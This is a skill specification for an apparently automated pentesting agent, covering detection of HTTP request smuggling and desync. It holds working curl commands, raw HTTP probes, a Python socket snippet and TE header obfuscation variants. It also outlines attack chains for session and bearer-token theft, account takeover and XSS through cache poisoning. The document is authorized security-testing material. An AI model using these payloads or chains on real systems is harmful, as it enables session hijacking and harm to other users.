---
skill_id: skill.family.http_request_smuggling
name: HTTP Request Smuggling / Desync
version: 1.1.0
category: vulnerability_testing
family_id: http_request_smuggling
phase_ids:
- P05
- P12
- P16
status: approved
supported_target_types:
- url
- subdomain
- domain
risk_level: high
noise_level: medium
requires_authorization: true
required_tools:
- smuggling_probe
optional_tools:
- nuclei
- curl-headers
fallback_tools:
- nuclei
- curl-headers
evidence_required:
- request_response_pair
- validation_signal
exit_criteria:
  minimum_tools_attempted: 1
  minimum_evidence_items: 1
  validator_required: true
retry_policy:
  max_attempts: 2
  change_payload_on_retry: true
attack_chain_opportunities: []
allowed_execution_modes:
- safe_validation
- controlled_pentest
safety_rules:
  destructive_payloads_allowed: false
  scope_guard_required: true
legacy_skill_ids:
- skill.vuln.http_request_smuggling
aliases:
- request smuggling
- http smuggling
- te cl
- cl te
- http/2 downgrade
- chunked encoding
- client side desync
- desync
source_report_ids: []
changelog:
- version: 1.0.0
  date: '2026-11-24'
  change: Unificação na família canônica http_request_smuggling (skill.family.*), derivada de test_families.py
  requires_human_review: false
---
# Objective

HTTP Request Smuggling / Desync — Dessincronização front-end/back-end: resposta diferencial ou envenenamento de socket com prefixo canário.

Família canônica `http_request_smuggling` (registro: `backend/app/services/test_families.py`).
IDs legados que creditam esta família: `skill.vuln.http_request_smuggling`.

# When To Use

- Fase(s) primária(s): P12
- Fases relacionadas: P05, P12, P16
- Gatilhos/aliases: request smuggling, http smuggling, te cl, cl te, http/2 downgrade, chunked encoding, client side desync, desync

# Preconditions

- Superfície correspondente descoberta nas fases de recon (P01–P09)
- Autorização de teste ativo conforme `safety_rules`
- Ferramentas da família disponíveis no runner: `smuggling_probe`

# Execution Strategy

1. CL.TE: Content-Length maior que chunk → back-end espera → timeout diferencial
2. confirmar sempre com técnica cruzada (CL.TE e TE.CL) antes de reportar

# Tool Mapping

| Tool | Purpose | When |
|------|---------|------|
| smuggling_probe | diferencial de timing read-only | stage 1 |

# Payload Candidates

- `CL.TE canary prefix`
- `TE.CL timeout probe`
- `HTTP/2 downgrade: Content-Length vs :path`

# Expected Evidence

| Evidence Type | Description | Required |
|--------------|-------------|---------|
- strong: timeout diferencial reproduzível nas duas direções
- strong: prefixo canário refletido em resposta alheia (lab)
- weak: um único timeout isolado

Política de evidência: smuggling: 1 timeout = hypothesis; exigir reprodução cruzada

# Validation Logic

- **Sinal de confirmação**: Dessincronização front-end/back-end: resposta diferencial ou envenenamento de socket com prefixo canário.
- **Método seguro**: Sonda CL.TE/TE.CL com timeout diferencial e canário inócuo — sem envenenar filas de terceiros.
- **Ferramentas de confirmação**: `smuggling_probe`

Status: `validated` somente com o sinal forte; evidência fraca = `candidate`;
ausência de superfície = `not_applicable` (nunca silêncio).

# Retry Strategy

- Tentativa 1: ferramenta primária da família
- Tentativa 2: fallback com encoding/payload alternativo (ver pack operacional)

# Post-Execution Updates

```json
{
  "cross_phase_memory.http_request_smuggling": ["<achados da família>"],
  "phase_ledger.<fase>.status": "completed|partial|blocked",
  "family": "http_request_smuggling"
}
```

# Changelog

### 1.1.0
- Consolidado o conteúdo detalhado das skills legadas (skill.vuln.http_request_smuggling) nesta família.

### 1.0.0
- Source: unificação de nomenclatura (skill.family.*) — registro canônico de famílias
- Approved by: platform
- Approved at: 2026-11-24T00:00:00Z

## Técnicas Detalhadas (Consolidado das Skills Legadas)

### skill.vuln.http_request_smuggling — HTTP Request Smuggling Risk Validation

> Fonte: `skills/vulnerability_testing/http_request_smuggling.md` (superseded_by skill.family.http_request_smuggling)

### Objective

Validate HTTP Request Smuggling (HRS) risk, where a mismatch between how a front-end proxy and back-end server parse HTTP request boundaries allows an attacker to "smuggle" a partial request prefix into the next legitimate user's request. This enables session hijacking, cache poisoning, WAF bypass, or forced redirects.

### When To Use

Use when reports or memory mention:
- HTTP Request Smuggling or HTTP Desync
- Session cookie theft via HRS
- Web cache poisoning via request smuggling
- HRS on CDN/load balancer (Cloudflare, Nginx, Apache)
- `Transfer-Encoding` and `Content-Length` conflict
- HRS chained with XSS or SSRF to amplify impact

### Preconditions

- Target uses a front-end proxy + back-end server chain (common with CDNs, load balancers, reverse proxies).
- HTTP/1.1 is in use (HTTP/2 has different smuggling characteristics — HTTP/2→HTTP/1.1 downgrade).
- Authorization explicitly includes desync testing.
- Session hijack reproduction requires human review.

### Offensive Reasoning

- O que essa descoberta pode permitir? Prefix injection into other users' requests, session theft, cache poisoning.
- Isso pode gerar pivo? Yes, capturing admin session tokens or poisoning shared cache can escalate impact severely.
- Isso pode expor credenciais? Session cookies captured from other users' requests → account takeover.
- Isso pode aumentar superficie? Yes, reveals proxy/backend parsing mismatches.
- Isso pode virar attack path? Yes, HRS + XSS or HRS + cache poisoning creates high-impact chains.

Common HackerOne HRS patterns (TOP100UPVOTED):
- **CL.TE desync**: Front-end uses `Content-Length`, back-end uses `Transfer-Encoding`. Attacker uses both headers → back-end leaves residual data that prefixes the next request.
- **TE.CL desync**: Front-end uses `Transfer-Encoding`, back-end uses `Content-Length`.
- **TE.TE obfuscation**: Both servers support `Transfer-Encoding` but one can be confused by obfuscated TE header (`Transfer-Encoding: chunked, chunked`).
- **H2.CL desync**: HTTP/2 front-end downgrades to HTTP/1.1; conflicting Content-Length poisons downstream.
- **Session stealing**: Smuggled `GET /` poison causes victim's request to be appended to attacker's smuggled request — attacker receives victim's `Cookie` header in response body.

### Execution Strategy

**HOW to detect CL.TE smuggling (timing-based):**
```bash
### CL.TE timing test: front-end uses Content-Length, back-end uses Transfer-Encoding
### The chunk "0\r\n\r\n" terminates the chunked body; the remaining bytes are queued
### If the back-end hangs waiting for the next chunk: timing delta confirms CL.TE

### Method: send a request where CL says more data is coming but chunks are terminated
### Expected: if CL.TE exists, the back-end hangs ~10s waiting for the promised Content-Length bytes

time curl -s -X POST "https://target.com/" \
  -H "Content-Length: 6" \
  -H "Transfer-Encoding: chunked" \
  -H "Connection: keep-alive" \
  --data-binary $'0\r\n\r\nX' \
  -w "\n--- Time: %{time_total}s Status: %{http_code} ---\n"
### If takes >5s: CL.TE timing signal (back-end is waiting)
### Repeat 2-3x to confirm timing is consistent, not network jitter
```

**HOW to detect TE.CL smuggling (timing-based):**
```bash
### TE.CL timing test: front-end uses Transfer-Encoding, back-end uses Content-Length
### Send chunked request with Content-Length that claims less data than the chunks provide
### Back-end reads fewer bytes and leaves residual data in the connection

time curl -s -X POST "https://target.com/" \
  -H "Transfer-Encoding: chunked" \
  -H "Content-Length: 4" \
  -H "Connection: keep-alive" \
  --data-binary $'12\r\n\r\nGPOST / HTTP/1.1\r\n\r\n0\r\n\r\n' \
  -w "\n--- Time: %{time_total}s Status: %{http_code} ---\n"
```

**HOW to test TE.TE obfuscation:**
```bash
### Try obfuscated Transfer-Encoding headers to confuse one server
### Use all variants — one server may parse it, the other may ignore it

for te_variant in \
  "chunked" \
  "chunked, chunked" \
  "x-custom-tag; name=\"chunked\"" \
  "chunked\r\nTransfer-encoding: x" \
  " chunked" \
  "CHUNKED"; do
  
  echo "Testing TE: $te_variant"
  time curl -s -X POST "https://target.com/" \
    -H "Transfer-Encoding: $te_variant" \
    -H "Content-Length: 6" \
    --data-binary $'0\r\n\r\nX' \
    -o /dev/null \
    -w "Status: %{http_code} Time: %{time_total}s\n"
done
```

**HOW to confirm with differential response (safe — no session capture):**
```bash
### CL.TE differential confirmation
### The smuggled prefix should cause the next request to receive an error

### Request 1: smuggle a partial GET prefix
curl -s -X POST "https://target.com/" \
  -H "Content-Length: 49" \
  -H "Transfer-Encoding: chunked" \
  --data-binary $'0\r\n\r\nGET /smuggled-nonexistent-path-1337 HTTP/1.1\r\nFoo: bar' \
  -o /dev/null -w "STATUS: %{http_code}\n"

### Request 2: normal GET immediately after
curl -s "https://target.com/" \
  -H "Connection: close" \
  -w "STATUS: %{http_code}\n"
### If Request 2 returns "GET /smuggled-nonexistent-path-1337" error or 404 for the smuggled path:
### CL.TE smuggling confirmed
```

**Note on safe boundaries:**
- Do NOT attempt session capture against real users (requires concurrent connection + real victim traffic).
- Timing-based detection and differential response probes are safe single-connection tests.
- All session-hijack reproduction requires human review approval.

### Tool Mapping

- curl: manual desync probe with raw HTTP control.
- nuclei: optional HTTP smuggling detection templates.
- manual_http_probe: fallback for H2.CL downgrades or complex proxy chains.

### Payload Candidates

CL.TE probe:
```http
POST / HTTP/1.1
Host: target.com
Content-Length: 6
Transfer-Encoding: chunked

0

X
```

TE.CL probe:
```http
POST / HTTP/1.1
Host: target.com
Transfer-Encoding: chunked
Content-Length: 4

12
GPOST / HTTP/1.1

0

```

TE.TE obfuscation variants:
```
Transfer-Encoding: xchunked
Transfer-Encoding : chunked
Transfer-Encoding: chunked
Transfer-Encoding: chunked
Transfer-Encoding[TAB]: chunked
X: X\nTransfer-Encoding: chunked
```

### MCP Execution Requirements

Compile a Tool Plan for `curl` via MCP. Evidence must include timing delta, differential response pair and safety statement (no session capture). Human review is required before any session-hijack or cache-poisoning exploitation step.

### Expected Evidence

For each HRS test:

- `proxy_backend_stack`: front-end proxy (CDN/Nginx/Apache) and back-end server type (if known).
- `desync_type`: CL.TE / TE.CL / TE.TE / H2.CL.
- `timing_probe_results`: timing of the probe request vs baseline (3 runs each to account for jitter).
- `differential_response_proof`: Request 1 (smuggle) → Request 2 (normal) showing the smuggled prefix affected Request 2's response.
- `safety_statement`: confirmation that no real session capture or real-user impact was attempted.
- `reproduction_plan`: documented attack scenario for human review (session theft, cache poisoning, WAF bypass).

**HOW to confirm HRS:**
- Timing: probe takes >5s consistently while normal request takes <1s (3-run average).
- Differential: second request returns an error/response referencing the smuggled path/headers.
- Both of these together = strong HRS evidence.

### Validation Logic

**HOW to validate — step by step:**

1. **Establish baseline**: Normal POST request timing (3 runs, average).
2. **CL.TE probe**: Send conflicting CL + TE headers. If timing increases significantly → CL.TE desync candidate.
3. **Differential confirmation**: Smuggle a partial request in Request 1; send normal Request 2 immediately after. If Request 2 shows the smuggled data → desync confirmed.
4. **Classify desync type**: Based on which headers cause the timing/differential delta.
5. **Run negative control**: Send same probe with `Connection: close` — should NOT produce timing delta (confirms it's the keep-alive desync, not server slowness).

Status decisions:
- `validated`: Differential response confirms smuggled prefix affected a subsequent request (different path error, smuggled headers reflected in response 2).
- `partial`: Timing delta consistent across 3 runs but no differential response confirmation obtained.
- `inconclusive`: Timing jitter inconsistent, no differential response; server may not support keep-alive or uses HTTP/2 end-to-end.
- `blocked`: Session capture would require real-user traffic; scope limited to timing probes only.

### Retry Strategy

Retry with TE obfuscation variants if initial CL.TE or TE.CL fails. Try different paths (not just `/`). Test both `GET` and `POST` as the method for smuggled prefix. If HTTP/2 is suspected, check for H2.CL downgrade.

#### reddelexc Techniques (2.1.0)

##### HTTP/2 Request Smuggling Vectors
HTTP/2 introduces new smuggling surfaces beyond CL.TE/TE.CL:
```bash
### H2.CL attack: HTTP/2 request with Content-Length header (forbidden in spec but some servers allow)
### H2.TE: HTTP/2 request with Transfer-Encoding header
### Test with h2cSmuggler or Burp's HTTP/2 scanner
python3 h2cSmuggler.py -u https://target.com/
```

##### Client-Side Desync (CVE-2024-21733 Apache Tomcat)
Unlike server-side smuggling, CSD attacks target the victim's browser:
```
1. Attacker controls a page the victim visits
2. The page sends a cross-origin request that "poisons" the victim's TCP connection with the target
3. Victim's subsequent legitimate request gets prepended with attacker-controlled prefix
4. Result: victim's credentials/session sent to attacker-controlled endpoint
```

##### CR-to-Hyphen Conversion Abuse
Some reverse proxies convert CR characters in header values to hyphens instead of rejecting:
```
Transfer-Encoding: chunked
X-Real-Header: value
→ proxy converts to: Transfer-Encoding: chunked-X-Real-Header: value
→ backend sees: TE: chunked (partial)
```
Test: inject `\r` in various header values, observe if backend treats it as header separator.

##### Mass Account Takeover via Smuggling (Slack pattern)
```
1. Smuggle a partial request prefix that captures victim's Authorization header
2. Inject: POST /api/create-session HTTP/1.1
Authorization: Bearer
3. Victim's next request appends their Bearer token → attacker receives it via /api/create-session response
```

#### codebygk Techniques (3.0.0)

##### HTTP/2 Direct Request Smuggling ($7,500)
HTTP/2 doesn't use chunked encoding but front-ends may downgrade to HTTP/1.1:
```bash
### Detect H2 → H1 downgrade (proxy strips TE header, backend trusts CL)
curl -v --http2 "https://target.com/" 2>&1 | grep -i "< HTTP"
### If HTTP/2 to backend: test H2 request smuggling with contradictory CL/TE
### Tool: h2csmuggler for detecting HTTP/2 cleartext upgrade smuggling
### h2csmuggler -x https://target.com/ https://target.com/admin
### Safe probe: append a request to /404test and check if next user sees 404
```

##### Stored XSS via Request Smuggling (PayPal — $20,000 / $18,900)
Smuggling a poisoned response into another user's HTTP session:
```bash
### Step 1: Confirm CL.TE or TE.CL desync on the target
### Step 2: Smuggle a response that includes XSS payload in reflected content
### Step 3: Normal user's request receives poisoned response with attacker JS
### PayPal pattern: signin page cache poisoned via smuggled 200 response
### Validation (safe): smuggle a request to /404uniquetest and check server logs
### for unexpected 404 hits = request smuggling confirmed (no XSS needed for PoC)
```

##### Transfer-Encoding Obfuscation Variants
Back-end servers may parse TE headers differently from front-ends:
```bash
### Obfuscated TE headers that confuse different parsers:
### Transfer-Encoding: xchunked
### Transfer-Encoding : chunked  (space before colon)
### Transfer-Encoding: chunked\r\nTransfer-Encoding: x  (dual header)
### X: X\nTransfer-Encoding: chunked  (hidden via other header)
### Test with curl: craft raw HTTP/1.1 request with conflicting headers
python3 -c "
import socket
s = socket.create_connection(('target.com', 80))
req = b'POST / HTTP/1.1\r\nHost: target.com\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nG'
s.send(req)
print(s.recv(1024))
"
```

### Chaining Opportunities

- HRS + session cookie theft → account takeover (human review required).
- HRS + cache poisoning → XSS/redirect served to all users from CDN cache.
- HRS + WAF bypass → previously blocked payloads executed after desync.
- HRS + reflected XSS → amplified impact via smuggled script injection.

### False Positive Controls

- Run timing probes 3x and compare against baseline average (network jitter causes false timing).
- Use `Connection: close` as negative control (eliminates keep-alive false positives).
- Differential response must reference the smuggled content — generic errors don't count.

### Post-Execution Updates

Update proxy-chain memory, desync hypotheses, human review queue and attack path candidates.

#### Changelog

##### 3.0.0
- Source: codebygk/hackerone-bug-bounty-reports
- Change type: technique_enrichment
- Added: HTTP/2 direct smuggling ($7.5k), stored XSS via smuggling (PayPal $20k/$18.9k), TE header obfuscation variants for parser confusion.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 2.1.0
- Source: reddelexc/hackerone-reports
- Change type: technique_enrichment
- Added: HTTP/2 smuggling vectors, client-side desync (CVE-2024-21733), CR-to-hyphen conversion, mass ATO via smuggling from reddelexc TOPHTTPREQUESTSMUGGLING.
- Approved by: human_review
- Approved at: 2026-05-25T00:00:00Z

##### 1.0.0
- Source: hackerone-tops-reports-2026-05-20
- Change type: initial_skill
- Added learning: CL.TE, TE.CL, TE.TE obfuscation, H2.CL desync from TOP100UPVOTED and TOPACCOUNTTAKEOVER session hijacking patterns.
- Approved by: human_review
- Approved at: 2026-05-20T00:00:00Z
